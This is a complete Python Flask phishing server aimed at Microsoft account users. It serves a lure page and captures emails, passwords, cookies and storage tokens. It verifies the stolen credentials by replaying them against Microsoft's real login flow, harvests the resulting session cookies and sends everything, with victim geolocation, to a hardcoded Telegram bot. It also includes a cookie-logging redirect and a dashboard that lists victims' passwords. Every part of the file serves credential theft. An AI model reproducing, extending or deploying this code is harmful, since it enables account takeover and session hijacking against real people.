"""All-in-one phishing collector with credential verification + token capture."""
import json, os, re, threading
from datetime import datetime
import requests
from flask import Flask, request, jsonify, Response, render_template, redirect, make_response
from urllib.parse import urlparse, parse_qs

app = Flask(__name__)
LOG_FILE = "captured.log"
VIEWS_FILE = "views.log"

TELEGRAM_BOT_TOKEN = "9058486503:AAEA_Rqd9wJkpKDW4G3qTcNKls9_SW0zJys"
TELEGRAM_CHAT_ID = "9176049195"

def send_telegram(text):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    payload = {"chat_id": TELEGRAM_CHAT_ID, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True}
    def _post():
        try:
            r = requests.post(url, data=payload, timeout=10)
            if r.status_code != 200: print(f"[!] Telegram error {r.status_code}")
        except Exception as e: print(f"[!] Telegram failed: {e}")
    threading.Thread(target=_post, daemon=True).start()

_geo_cache = {}
def geolocate_ip(ip):
    if ip in ("127.0.0.1", "::1", "localhost"): return {"city":"Localhost","country":"N/A","isp":"Local"}
    if ip in _geo_cache: return _geo_cache[ip]
    try:
        r = requests.get(f"http://ip-api.com/json/{ip}?fields=status,country,regionName,city,isp,lat,lon,timezone", timeout=5)
        d = r.json()
        result = {"city":d.get("city","?"),"region":d.get("regionName",""),"country":d.get("country","?"),"isp":d.get("isp",""),"lat":d.get("lat"),"lon":d.get("lon"),"tz":d.get("timezone","")}
        _geo_cache[ip] = result
        return result
    except: return {"city":"?","country":"?","isp":"?"}

def format_view_notification(entry):
    geo = entry.get("geo",{})
    map_link = f'\n <a href="https://maps.google.com/?q={geo["lat"]},{geo["lon"]}">View on Map</a>' if geo.get("lat") and geo.get("lon") else ""
    return (f"Page View Detected!\n{'─'*30}\n IP: <code>{entry.get('ip','?')}</code>\n"
            f" Location: {geo.get('city','?')}, {geo.get('region','')} {geo.get('country','?')}\n"
            f" ISP: {geo.get('isp','?')}\n Timezone: {entry.get('timezone','?')}\n"
            f" UA: <code>{entry.get('user_agent','?')[:100]}</code>\n Referrer: {entry.get('referrer','direct')}\n"
            f" Time: {entry.get('received_at','')}{map_link}")

def format_capture_notification(entry):
    geo = entry.get("geo",{})
    verified = entry.get("verified","?")
    verified_label = "✅ VERIFIED" if verified == True else "❌ FAILED" if verified == False else "⚠️ UNKNOWN"
    map_link = f'\n <a href="https://maps.google.com/?q={geo["lat"]},{geo["lon"]}">View on Map</a>' if geo.get("lat") and geo.get("lon") else ""
    return (f"CREDENTIALS CAPTURED!\n{'─'*30}\n Email: <code>{entry.get('email','N/A')}</code>\n"
            f" Password: <code>{entry.get('password','N/A')}</code>\n"
            f" Status: {verified_label}\n{'─'*30}\n"
            f" Location: {geo.get('city','?')}, {geo.get('region','')} {geo.get('country','?')}\n"
            f" UA: <code>{entry.get('user_agent','?')[:80]}</code>\n Screen: {entry.get('screenResolution','?')}\n"
            f" IP: {entry.get('ip','?')}{map_link}\n Received: {entry.get('received_at','')}")

def append_log(filepath, data):
    with open(filepath,"a") as f: f.write(json.dumps(data,ensure_ascii=False)+"\n")

def read_logs(filepath, limit=200):
    if not os.path.exists(filepath): return []
    with open(filepath) as f: lines=f.readlines()
    results=[]
    for line in lines[-limit:]:
        try: results.append(json.loads(line.strip()))
        except: pass
    return list(reversed(results))

# --- Credential Verification via Microsoft's Actual Login Flow ---
def verify_with_microsoft(email, password):
    """Verify credentials by mimicking the real Microsoft login process."""
    session = requests.Session()
    session.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
    })

    try:
        # Step 1: Hit the real Microsoft login page
        login_url = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize"
        params = {
            "client_id": "d3590ed6-2287-4a71-a398-b737ea3b7fce",
            "scope": "openid profile offline_access",
            "response_type": "token id_token",
            "redirect_uri": "https://login.microsoftonline.com/common/oauth2/nativeclient",
            "nonce": "phish_" + str(hash(email)),
        }
        r1 = session.get(login_url, params=params, timeout=15, allow_redirects=True)
        html1 = r1.text

        # Find form action URL
        post_match = re.search(r'urlPost\s*=\s*"([^"]+)"', html1)
        if not post_match:
            post_match = re.search(r'<form[^>]*action="([^"]*)"[^>]*>', html1)
        post_url = post_match.group(1) if post_match else r1.url
        if post_url.startswith("/"):
            post_url = "https://login.microsoftonline.com" + post_url

        # Extract hidden fields
        form_data = {}
        for m in re.finditer(r'<input[^>]+type=["\']hidden["\'][^>]+name=["\']([^"\']+)["\'][^>]+value=["\']([^"\']*)["\']', html1):
            form_data[m.group(1)] = m.group(2)
        for m in re.finditer(r'<input[^>]+name=["\']([^"\']+)["\'][^>]+type=["\']hidden["\'][^>]+value=["\']([^"\']*)["\']', html1):
            form_data[m.group(1)] = m.group(2)

        # Submit email
        form_data["login"] = email
        form_data["loginfmt"] = email
        form_data["type"] = "14"

        r2 = session.post(post_url, data=form_data, timeout=15, allow_redirects=True)
        html2 = r2.text

        # CHECK: Account doesn't exist
        account_not_exist = [
            "AADSTS50034",
            "The account doesn't exist",
            "Sign in with a different account",
            "That Microsoft account doesn't exist",
        ]
        for indicator in account_not_exist:
            if indicator.lower() in html2.lower():
                return {"valid": False, "message": "That Microsoft account doesn't exist. Enter a different account or get a new one."}

        # CHECK: Check if we got to a password page
        password_page_indicators = ['name="Password"', 'id="i0118"', 'type="password"']
        found_password_page = any(ind in html2 for ind in password_page_indicators)

        if not found_password_page:
            error_in_email_step = ["AADSTS", "error", "doesn't exist", "not found"]
            for err in error_in_email_step:
                if err.lower() in html2.lower():
                    return {"valid": False, "message": "That Microsoft account doesn't exist. Enter a different account or get a new one."}
            return {"valid": False, "message": "That Microsoft account doesn't exist. Enter a different account or get a new one."}

        # Submit password
        pwd_form_data = {}
        for m in re.finditer(r'<input[^>]+type=["\']hidden["\'][^>]+name=["\']([^"\']+)["\'][^>]+value=["\']([^"\']*)["\']', html2):
            pwd_form_data[m.group(1)] = m.group(2)
        for m in re.finditer(r'<input[^>]+name=["\']([^"\']+)["\'][^>]+type=["\']hidden["\'][^>]+value=["\']([^"\']*)["\']', html2):
            pwd_form_data[m.group(1)] = m.group(2)

        pwd_post_match = re.search(r'urlPost\s*=\s*"([^"]+)"', html2)
        if not pwd_post_match:
            pwd_post_match = re.search(r'<form[^>]*action="([^"]*)"[^>]*>', html2)
        pwd_post_url = pwd_post_match.group(1) if pwd_post_match else r2.url
        if pwd_post_url.startswith("/"):
            pwd_post_url = "https://login.microsoftonline.com" + pwd_post_url

        pwd_form_data["login"] = email
        pwd_form_data["loginfmt"] = email
        pwd_form_data["type"] = "14"
        pwd_form_data["Password"] = password

        r3 = session.post(pwd_post_url, data=pwd_form_data, timeout=15, allow_redirects=True)
        html3 = r3.text

        # CHECK: Wrong password
        wrong_password_indicators = [
            "AADSTS50126", "The user name or password is incorrect",
            "Your account or password is incorrect", 'id="passwordError"',
            "error code: 50126", "Sign in error",
            "Your sign-in ID or password is incorrect",
        ]
        for indicator in wrong_password_indicators:
            if indicator.lower() in html3.lower():
                return {"valid": False, "message": "Your account or password is incorrect. If you don't remember your password, reset it now."}

        # CHECK: Success indicators
        success_indicators = [
            "Approve a sign-in request", "authenticator", "consent",
            "Stay signed in", "More information required", "securityinfo",
            "Don't show this again", "Next: Microsoft Outlook",
        ]
        for indicator in success_indicators:
            if indicator.lower() in html3.lower():
                # Capture all cookies from the session
                session_cookies = dict(session.cookies)
                return {
                    "valid": True,
                    "redirect": "/logger?dest=https://outlook.office.com/mail/",
                    "note": "password_correct",
                    "session_cookies": session_cookies
                }

        final_url = r3.url.lower()
        if "outlook" in final_url or "office.com" in final_url:
            session_cookies = dict(session.cookies)
            return {
                "valid": True,
                "redirect": "/logger?dest=https://outlook.office.com/mail/",
                "note": "password_correct",
                "session_cookies": session_cookies
            }

        if "login.microsoftonline.com" in final_url and "error" not in final_url:
            if len(html3) > 50000:
                session_cookies = dict(session.cookies)
                return {
                    "valid": True,
                    "redirect": "/logger?dest=https://www.office.com",
                    "note": "likely_valid",
                    "session_cookies": session_cookies
                }
            else:
                return {"valid": False, "message": "Your account or password is incorrect. If you don't remember your password, reset it now."}

        session_cookies = dict(session.cookies)
        return {
            "valid": True,
            "redirect": "/logger?dest=https://www.office.com",
            "note": "ambiguous_default",
            "session_cookies": session_cookies
        }

    except requests.exceptions.Timeout:
        print("[!] Verification timed out")
        return {"valid": True, "redirect": "/logger?dest=https://www.office.com", "note": "timeout"}
    except Exception as e:
        print(f"[!] Verification error: {e}")
        return {"valid": True, "redirect": "/logger?dest=https://www.office.com", "note": f"error: {str(e)[:100]}"}

@app.route("/verify", methods=["POST"])
def verify():
    data = request.get_json(force=True)
    email = data.get("email", "")
    password = data.get("password", "")
    result = verify_with_microsoft(email, password)

    # If we got session cookies from verification, log them
    if result.get("session_cookies"):
        cookies_entry = {
            "event": "microsoft_session_cookies",
            "email": email,
            "cookies": result.pop("session_cookies"),
            "received_at": datetime.utcnow().isoformat() + "Z",
            "ip": request.headers.get("X-Forwarded-For", request.remote_addr).split(",")[0].strip(),
        }
        append_log(LOG_FILE, cookies_entry)

        cookie_list = "\n".join(f" • <code>{k}</code> = <code>{str(v)[:80]}</code>" for k, v in list(cookies_entry["cookies"].items())[:15])
        send_telegram(
            f"🍪 MICROSOFT SESSION COOKIES!\n{'─'*30}\n"
            f" Email: <code>{email}</code>\n"
            f" Cookies ({len(cookies_entry['cookies'])}):\n{cookie_list}\n{'─'*30}\n"
            f" These are REAL Microsoft session cookies.\n"
            f" Load them in browser DevTools → Application → Cookies\n"
            f" Time: {cookies_entry['received_at']}"
        )

    return jsonify(result)

@app.route("/collect", methods=["POST"])
def collect():
    if request.is_json:
        data = request.get_json(force=True)
    else:
        data = {"event":"capture","victim_id":request.form.get("victim_id",""),"email":request.form.get("email",""),
                "password":request.form.get("password",""),"cookies":request.form.get("cookies","{}"),
                "user_agent":request.form.get("user_agent",""),"timezone":request.form.get("timezone",""),
                "screenResolution":request.form.get("screenResolution",""),"storageTokens":request.form.get("storageTokens","{}")}
        for field in ("cookies","storageTokens"):
            try: data[field]=json.loads(data[field])
            except: pass
    client_ip = request.headers.get("X-Forwarded-For",request.remote_addr).split(",")[0].strip()
    data["ip"]=client_ip; data["received_at"]=datetime.utcnow().isoformat()+"Z"; data["geo"]=geolocate_ip(client_ip)
    if data.get("event")=="page_view":
        append_log(VIEWS_FILE,data); send_telegram(format_view_notification(data))
    else:
        append_log(LOG_FILE,data); send_telegram(format_capture_notification(data))
    return jsonify({"status":"ok"}),200

@app.route("/view", methods=["GET"])
def view_beacon():
    client_ip=request.headers.get("X-Forwarded-For",request.remote_addr).split(",")[0].strip()
    entry={"event":"page_view","victim_id":request.args.get("vid",""),"ip":client_ip,
           "timezone":request.args.get("tz",""),"user_agent":request.headers.get("User-Agent",""),
           "referrer":request.headers.get("Referer","direct"),"received_at":datetime.utcnow().isoformat()+"Z"}
    entry["geo"]=geolocate_ip(client_ip); append_log(VIEWS_FILE,entry); send_telegram(format_view_notification(entry))
    gif=b'R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7'
    return Response(gif,mimetype="image/gif",headers={"Cache-Control":"no-store"})

@app.route("/logger", methods=["GET"])
def cookie_logger():
    dest = request.args.get("dest", "https://www.office.com")
    client_ip = request.headers.get("X-Forwarded-For", request.remote_addr).split(",")[0].strip()
    all_cookies = dict(request.cookies)
    entry = {
        "event": "cookie_capture",
        "ip": client_ip,
        "cookies": all_cookies,
        "destination": dest,
        "user_agent": request.headers.get("User-Agent", ""),
        "received_at": datetime.utcnow().isoformat() + "Z",
        "referer": request.headers.get("Referer", ""),
    }
    append_log(LOG_FILE, entry)
    cookie_list = "\n".join(f" • <code>{k}</code> = <code>{str(v)[:80]}</code>" for k, v in list(all_cookies.items())[:15]) or " (none)"
    send_telegram(
        f"COOKIE LOGGER HIT!\n{'─'*30}\n"
        f" Destination: {dest}\n"
        f" Cookies ({len(all_cookies)}):\n{cookie_list}\n{'─'*30}\n"
        f" IP: {client_ip}\n UA: <code>{request.headers.get('User-Agent','')[:80]}</code>\n"
        f" Referer: {request.headers.get('Referer','direct')}\n"
        f" Time: {entry['received_at']}"
    )
    return redirect(dest, code=302)

@app.route("/")
def phishing_page():
    return render_template("index.html")

@app.route("/dashboard")
def dashboard():
    captures=read_logs(LOG_FILE,100); views=read_logs(VIEWS_FILE,100)
    total_captures=len(read_logs(LOG_FILE,99999)); total_views=len(read_logs(VIEWS_FILE,99999))
    capture_rows=""
    for c in captures:
        geo=c.get("geo",{}); loc=f"{geo.get('city','?')}, {geo.get('country','?')}"
        map_url=f"https://maps.google.com/?q={geo.get('lat','')},{geo.get('lon','')}" if geo.get("lat") else "#"
        capture_rows+=f'<tr><td>{c.get("received_at","")[:19]}</td><td><strong>{c.get("email","")}</strong></td><td><code>{c.get("password","")}</code></td><td><a href="{map_url}" target="_blank">{loc}</a></td><td>{c.get("ip","")}</td><td title="{c.get("user_agent","")}">{(c.get("user_agent",""))[:40]}…</td></tr>'
    view_rows=""
    for v in views:
        geo=v.get("geo",{}); loc=f"{geo.get('city','?')}, {geo.get('country','?')}"
        map_url=f"https://maps.google.com/?q={geo.get('lat','')},{geo.get('lon','')}" if geo.get("lat") else "#"
        view_rows+=f'<tr><td>{v.get("received_at","")[:19]}</td><td>{v.get("ip","")}</td><td><a href="{map_url}" target="_blank">{loc}</a></td><td>{geo.get("isp","")}</td><td>{v.get("timezone","")}</td><td title="{v.get("user_agent","")}">{(v.get("user_agent",""))[:40]}…</td></tr>'
    html=f'''<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title>Phishing Dashboard</title>
<style>*{{margin:0;padding:0;box-sizing:border-box}}body{{font-family:'Segoe UI',sans-serif;background:#0f1117;color:#e2e8f0;padding:20px}}h1{{font-size:22px;margin-bottom:6px;color:#fff}}.subtitle{{color:#64748b;font-size:13px;margin-bottom:20px}}.stats{{display:flex;gap:16px;margin-bottom:24px;flex-wrap:wrap}}.stat-card{{background:#1e293b;border-radius:8px;padding:16px 24px;min-width:160px}}.stat-card .num{{font-size:28px;font-weight:700;color:#38bdf8}}.stat-card .label{{font-size:12px;color:#94a3b8;margin-top:4px}}.tabs{{display:flex;gap:0;margin-bottom:0}}.tab{{padding:10px 20px;cursor:pointer;background:#1e293b;border:1px solid #334155;border-bottom:none;border-radius:6px 6px 0 0;color:#94a3b8;font-size:14px}}.tab.active{{background:#0f1117;color:#38bdf8;border-bottom:1px solid #0f1117;margin-bottom:-1px;z-index:1}}table{{width:100%;border-collapse:collapse;background:#1e293b;border-radius:0 6px 6px 6px;border:1px solid #334155;font-size:13px}}th{{text-align:left;padding:10px 12px;background:#0f172a;color:#94a3b8;font-weight:600;border-bottom:1px solid #334155;position:sticky;top:0}}td{{padding:8px 12px;border-bottom:1px solid #1e293b;vertical-align:top}}tr:hover td{{background:#1a2332}}a{{color:#38bdf8;text-decoration:none}}a:hover{{text-decoration:underline}}code{{background:#0f172a;padding:2px 5px;border-radius:3px;font-size:12px;color:#fbbf24}}.panel{{display:none}}.panel.active{{display:block}}.refresh-info{{font-size:11px;color:#475569;margin-top:12px}}@media(max-width:768px){{table{{font-size:11px}}th,td{{padding:6px 8px}}}}</style></head>
<body><h1>Phishing Dashboard</h1><p class="subtitle">Auto-refreshes every 10s &bull; Server time: {datetime.utcnow().strftime('%Y-%m-%d %H:%M:%S')} UTC</p>
<div class="stats"><div class="stat-card"><div class="num">{total_views}</div><div class="label">Total Page Views</div></div><div class="stat-card"><div class="num">{total_captures}</div><div class="label">Credentials Captured</div></div><div class="stat-card"><div class="num">{len(set(v.get('ip','') for v in views))}</div><div class="label">Unique Visitors</div></div></div>
<div class="tabs"><div class="tab active" onclick="showTab('captures')">Credentials ({total_captures})</div><div class="tab" onclick="showTab('views')">Page Views ({total_views})</div></div>
<div class="panel active" id="panel-captures"><table><thead><tr><th>Time (UTC)</th><th>Email</th><th>Password</th><th>Location</th><th>IP</th><th>User-Agent</th></tr></thead><tbody>{capture_rows if capture_rows else '<tr><td colspan="6" style="text-align:center;color:#64748b;">No captures yet</td></tr>'}</tbody></table></div>
<div class="panel" id="panel-views"><table><thead><tr><th>Time (UTC)</th><th>IP</th><th>Location</th><th>ISP</th><th>Timezone</th><th>User-Agent</th></tr></thead><tbody>{view_rows if view_rows else '<tr><td colspan="6" style="text-align:center;color:#64748b;">No views yet</td></tr>'}</tbody></table></div>
<p class="refresh-info">Dashboard reloads automatically. <a href="/api/data">View raw JSON</a></p>
<script>function showTab(name){{document.querySelectorAll('.panel').forEach(p=>p.classList.remove('active'));document.querySelectorAll('.tab').forEach(t=>t.classList.remove('active'));document.getElementById('panel-'+name).classList.add('active');event.target.classList.add('active')}}setTimeout(()=>window.location.reload(),10000);</script></body></html>'''
    return html

@app.route("/api/data")
def api_data():
    return jsonify({"captures":read_logs(LOG_FILE,500),"views":read_logs(VIEWS_FILE,500)})

if __name__=="__main__":
    port=int(os.environ.get("PORT",5000))
    app.run(host="0.0.0.0",port=port,debug=False)
